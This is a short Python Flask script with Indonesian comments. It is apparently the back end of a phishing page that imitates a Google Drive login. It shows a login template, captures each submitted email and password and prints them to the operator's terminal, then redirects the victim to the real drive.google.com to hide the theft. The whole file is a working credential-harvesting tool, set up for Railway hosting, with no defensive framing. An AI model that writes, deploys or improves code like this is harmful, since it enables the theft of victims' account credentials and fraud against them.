import os
from flask import Flask, render_template, request, redirect

app = Flask(__name__)

@app.route('/', methods=['GET', 'POST'])
def login():
    if request.method == 'POST':
        # Menangkap data dari form HTML
        email = request.form.get('email')
        password = request.form.get('password')
        
        # Print ke terminal Termux
        print(f"\n[+] DATA MASUK -> Email: {email} | Password: {password}\n")
        
        # Lempar user ke Google Drive asli
        return redirect("https://drive.google.com")
        
    # Tampilkan halaman login
    return render_template('login.html')

if __name__ == '__main__':
    # Bagian ini yang diupdate biar Railway bisa ngatur port secara otomatis
    port = int(os.environ.get("PORT", 5000))
    app.run(host='0.0.0.0', port=port)
